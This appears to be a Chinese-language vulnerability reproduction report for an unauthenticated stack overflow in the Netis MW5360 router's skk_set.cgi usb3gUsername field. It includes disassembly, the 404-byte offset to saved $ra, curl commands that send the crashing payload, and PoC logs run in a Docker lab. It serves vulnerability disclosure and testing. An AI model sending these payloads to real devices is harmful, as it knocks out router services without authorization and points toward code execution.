# VULN-mw5360-53-stkof-settbl-usb3gusername —— Netis MW5360 V1.0.1.7563 skk_set.cgi time_set/usb3gUsername type16 Base64decode 栈缓冲溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→
  `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 →
  `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）`time_set` 表项 → `setTblList` 0x41653c
  → `loop_setTbl` 0x41552c 的 type 16 分支 0x416020
- 类型：**未认证栈缓冲溢出**（CWE-121 / CWE-787）——`loop_setTbl` 的 type 16 分支把 form 值
  `usb3gUsername`（base64 文本）交给 `Base64decode($fp+0x40, value)`，**调用没有长度参数**；
  解码结果超过帧里那个 0x100 字节栈缓冲（memset 于 0x415550）就写穿栈帧：解码 404 字节时
  写到 `$fp+0x1d4` 的已保存 `$ra`（0x194 字节越过缓冲起点）。MIB 描述符 `usb3gUsername`：
  type = 16、offset = 0x135、size = 32（libapmib 的 0x44 字节描述符表）。
- 字段语义（web 前端）：4G/USB 拨号用户名（`js/network_4g.js`：`me.usbData.usb3gUsername = data.usb3gUsername`）
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&time_set=1&wl_link=0&usb3gUsername=base64('A'*404)`
  （`time_set` 在 `CGI_SET_FUNC_MAP` 命中后走 `setTblList`→`loop_setTbl`；
  该函数在 descriptor 表 0x43d5d8 中找到字段名 `usb3gUsername` 的 type 16 项）
- 与同固件其他条目的区别：
  - 同一 `loop_setTbl` type 16 分支（0x416020）前面已有多条条目覆盖别的字段：
    VULN-mw5360-41（`ntpTimeZone`）、VULN-mw5360-43（`ddnsDomainName`）、
    VULN-mw5360-82/83（`smbUsername`）。**本条是未被覆盖的 MIB 字段 `usb3gUsername`**
    （descriptor offset 0x135、size 32），字段名、MIB 落点、描述符 entry 都不同；
    触发链与帧布局相同（同一 0x416020 分支）。
  - 不是 VULN-mw5360-23（`urlFilterList`/`comment`：解码 ≤0x100 不写穿栈，越界发生在
    `strcpy` 到 32 字节 MIB `comment` 字段）、不是 CVE-2026-152159（type 6 IP 分支）、
    不是 VULN-mw5360-24（getter 侧 `loop_getTbl` 的 Base64encode 栈溢出）。
- 可观察现象（对照 → 触发，均为本 PoC 在验证运行中的实测）：
  - 对照：`usb3gUsername` 解码 5 字节（`UTC+8`）→ HTTP 200 `["SUCCESS"]`，boa.log 无 segv
  - 对照：解码 **256 字节**（正好填满 0x100 缓冲，NUL 落在 `$fp+0x100`）→ `["SUCCESS"]`，无 segv
  - 对照：解码 **396 字节**（超出 0x100 缓冲 140 字节，停在 `$fp+0x1cb`，
    差 1 字节碰到 `$fp+0x1cc` 的已保存 `$s0`）→ `["SUCCESS"]`，无 segv
  - 触发：解码 **404 字节**（NUL 落到 `$fp+0x1d4` 已保存 `$ra`）→ HTTP 200 且 **body 为空**
    （CGI 在打印状态字之前就崩死），`/var/log/boa.log` 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带 segv_handler 0x407190）
  - 崩后：下一条 `skk_set.cgi` 请求 → `["LOCK"]`（死掉的 CGI 留下的全局锁）
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-53-stkof-settbl-usb3gusername.pcap` —— **110 帧**真实抓包，38412 字节，
    sha256 `0ffe0df9abbd6a11d454a69260cd9b163533e6be4588c4f9093b12db6969f0c2`
  - `poc/vuln-mw5360-53-stkof-settbl-usb3gusername.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发、单次稳定崩掉 CGI 子进程；已保存 `$ra` 被写到）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计「稳定崩溃」的 A:H。0x100 缓冲被写穿且已保存 `$ra` 被覆盖说明存在
控制流破坏的进一步潜力，但未证可控执行（§7），故不按 C/I 计分也不声称 RCE。）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler` 0x407900
  的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- 必须在**全新容器（出厂默认态）**上跑：一次崩溃会留下全局锁文件，之后所有 `skk_set`
  返回 `["LOCK"]`；本 PoC 的顺序把 3 个对照放在触发之前一次跑完。
- 触发所需字段：`mode_name=skk_set&time_set=1&wl_link=0&usb3gUsername=<base64>`。
  `time_set` 是 `CGI_SET_FUNC_MAP` 的键名（`get_form_value(params, "time_set")`），
  用于进入 `loop_set`→`setTblList`→`loop_setTbl`；随后由描述符表中的字段名
  `usb3gUsername` 命中该 type 16 项。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 body 是否为空和 boa.log 里的
  segv_handler 行。
- 描述符邻接字段（同一张 libapmib 表按 offset 排序，用于说明 MIB 落点）：
  `usb3gEnabled` 0x134 size 0 type 0；`usb3gUsername` 0x135 size 0 type 16；`usb3gPassword` 0x155 size 0 type 2。
- 只测了 `time_set` 触发的 `usb3gUsername` 字段本身；其它 type 16 字段走同一 0x416020 分支，
  不属本条。
- 逐长度边界表沿用 VULN-mw5360-41 对同一函数同一 0x100 缓冲的实测（5/256/396 不崩，
  404 命中 `$ra`）；本条在验证运行里重测了 5/256/396/404 四个点，未逐点重扫 397..420。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_w7a2 <镜像>`（只发布 80/tcp；
  本轮 `0.0.0.0:56693->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_w7a2 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名）
- 抓包：宿主机 `lo0`，filter `tcp port 56693`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7a2 "$IMG"
PORT=$(docker port mw5360_w7a2 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 一体化抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-53-stkof-settbl-usb3gusername.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-53-stkof-settbl-usb3gusername \
    --iface lo0 --capture-port $PORT --max-secs 30 --json

# 3) 回写 MANIFEST（换新容器，沿用已抓到 PCAP 的 nonce）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-53-stkof-settbl-usb3gusername.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-53-stkof-settbl-usb3gusername \
    --nonce RV-a045750fcc21fb34689005cb --update-manifest
```

手工最小复现（curl）：

```bash
OK=$(python3 -c "import base64;print(base64.b64encode(b'UTC+8').decode())")
T=$(python3 -c "import base64;print(base64.b64encode(b'A'*404).decode())")
# 对照（应 ["SUCCESS"]）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&wl_link=0&usb3gUsername=$OK"
# 触发（HTTP 200 空 body）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&wl_link=0&usb3gUsername=$T"
docker exec mw5360_w7a2 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-53-stkof-settbl-usb3gusername.pcap`；帧数 **110**；38412 字节；sha256 `0ffe0df9abbd6a11d454a69260cd9b163533e6be4588c4f9093b12db6969f0c2`
- nonce：`RV-a045750fcc21fb34689005cb`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现 **7** 次 =
  本次 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`
- 流内容：`GET /cgi-bin/skk_get.cgi?...routerState`（未登录态确认）；3 个对照
  `POST /cgi-bin/skk_set.cgi` → 200 `["SUCCESS"]`；触发 `POST` → 200 空 body；
  崩后 `POST` → 200 `["LOCK"]`；`GET /login.html` → 200

### 5.2 关键响应 / 日志

PoC 的逐项 `[PASS]` 行（取自一次全新容器上的手动运行；检查项与 repro-verify 验证运行一致，手动运行未带 nonce）：

```
target=http://127.0.0.1:56694 nonce=-
container=mw5360_w7a2
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: usb3gUsername=base64('UTC+8') -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: 5-byte usb3gUsername adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: usb3gUsername=base64('A'*256) (decoded == 0x100 buffer, NUL at $fp+0x100) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: 256 decoded bytes adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: usb3gUsername=base64('A'*396) (decoded 396: 140 bytes past the 0x100 buffer, stops before saved $s0) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: 396 decoded bytes adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: usb3gUsername=base64('A'*404) (decoded 404 -> saved $ra at $fp+0x1d4) does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 usb3gUsername=base64('A'*404) overflowed loop_setTbl's 0x100 stack buffer ($fp+0x40) in the type-16 Base64decode branch (MIB descriptor usb3gUsername, type=16, offset=0x135, size=32): decoded 404 bytes -> saved $ra at $fp+0x1d4 -> HTTP 200 empty body, boa.log gained './skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> ["LOCK"]; controls decoded 5/256/396 bytes -> ["SUCCESS"], no segv; login_flag=0
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
boa 仍在服务 `/login.html`（200）。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0（20 字节表项）；
  `time_set` 表项 f1 0x4148f4、f2 0x41493c、f3 0x4409d0；`loop_set` 在 0x419594 `jal setTblList`。
- `setTblList` 0x41653c：`get_form_value(params,"wl_idx")`（0x416560）为空 → 跳过 wlan 表；
  0x4165f0..0x416618 调用 `loop_setTbl(params, entry, 0x43d5d8 /* mib_table */,
  *(u32*)0x43b8e0 /* pMib */)`。
- `loop_setTbl` 0x41552c 帧 0x1d8：
  - 0x415550–0x415564：`memset($fp+0x40, 0, 0x100)`
  - 0x4155a0：`skk_get_http_value(params, entry, desc)`（desc+4 是内联字段名，
    走 `get_form_value` 取同名 form 值）
  - 0x44 字节表项：name@+4、type@+0x2c、offset@+0x30、size@+0x38、stride@+0x3a、sub@+0x3c
  - 0x4155d8 `sltiu t8,type,0x12` → 0x415e44 跳表 0x427ac8；**下标 16 → 0x416020**
- type 16 分支（0x416020..0x416068，无任何长度检查）：

```
00416020  addiu $t8, $fp, 0x40
00416024  move  a0, t8
00416028  lw    a1, 0x34($fp)     ; form 值（base64 文本）
0041602c  jal   Base64decode      ; PLT 0x42a370 —— 只有 2 个参数（dst, src）
00416034..00416054  descriptor.offset @0x30 -> pMib + offset
00416058  addiu $t8, $fp, 0x40
0041605c  move  a0, v0
00416060  move  a1, t8
00416064  jal   strcpy            ; decoded -> pMib + offset（无长度检查）
```

- `usb3gUsername` 的 MIB 描述符（libapmib.so 0x44 字节描述符表，名称内联在 +4）：
  **type = 16、offset = 0x135、size = 32、stride = 1**。
- `Base64decode` 在 `libapmib.so`（vaddr 0x193fc）：逐 4 字符写 3 字节，最后补 NUL；
  写出的长度就是解码长度 + 1，没有上限。
- `loop_setTbl` 的帧布局（已保存寄存器在 0x415530..0x415538 写入）：
  `$ra` 0x1d4($sp)、`$fp` 0x1d0($sp)、`$s0` 0x1cc($sp)；`$fp` 在 0x41553c 赋为 `$sp`，
  所以 `$fp+0x40` 缓冲起点到 `$ra` 的距离 = 0x1d4-0x40 = **0x194 = 404**。

### 5.4 对照/边界的第一手观测

- 3 个对照（解码 5 / 256 / 396 字节）→ `["SUCCESS"]`，boa.log segv_count 保持 0；
  解码 404 字节 → 200 空 body + segv_handler 行 + 之后 `["LOCK"]`。
- 与本固件 VULN-mw5360-41 报告 §2 的逐长度表一致（397..399 不崩，400 起崩，
  404 命中 `$ra`）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `usb3gUsername`=base64("UTC+8")（解码 5 字节） | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 对照 2 | 解码 256 字节 | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 对照 3 | 解码 396 字节 | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | 解码 404 字节 | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩后状态翻转
+ 服务存活」→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：解码 404 字节时已保存 `$ra` 被 NUL 覆盖最低字节；只到「崩掉 CGI」，
  未构造可跳转目标，也未试其它长度/字节去争夺 `$ra` 完全控制，故 CVSS 只按 A:H 记 7.5。
- **未重复逐长度扫 397..420**：沿用 VULN-mw5360-41 对同一 0x416020 分支的同函数实测。
- **未验证崩后 MIB 落点字段**：崩后 `skk_get` 返回的 JSON 被截短（约 1.8–4.3KB，随字段
  不同），因此本条没有把「MIB 落点 = 描述符 offset」作为 PoC 断言；offset/size 取自
  libapmib 描述符表，未在运行时直接读 netis.cgi 的 mib_table 0x43d5d8。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **抓包窗口截尾**：同 VULN-mw5360-41，repro-verify 在 PoC 退出后立即停 dumpcap，
  最后一条请求的响应可能未进 pcap；PoC 输出里已确认。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`
- `libapmib.so`：`Base64decode` 0x193fc、`Base64encode` 0x195b8；MIB 描述符表（0x44 字节记录）
- `REPORT-VULN-mw5360-41-stkof-settbl-ntptimezone.md`（同一 `loop_setTbl` type 16 分支，
  字段 ntpTimeZone；逐长度边界表与帧布局分析）
- `REPORT-VULN-mw5360-23-oobw-urlfilter-comment.md`、`REPORT-CVE-2026-152159.md`、
  `REPORT-VULN-mw5360-24-stkof-loopgettbl-domainname.md`
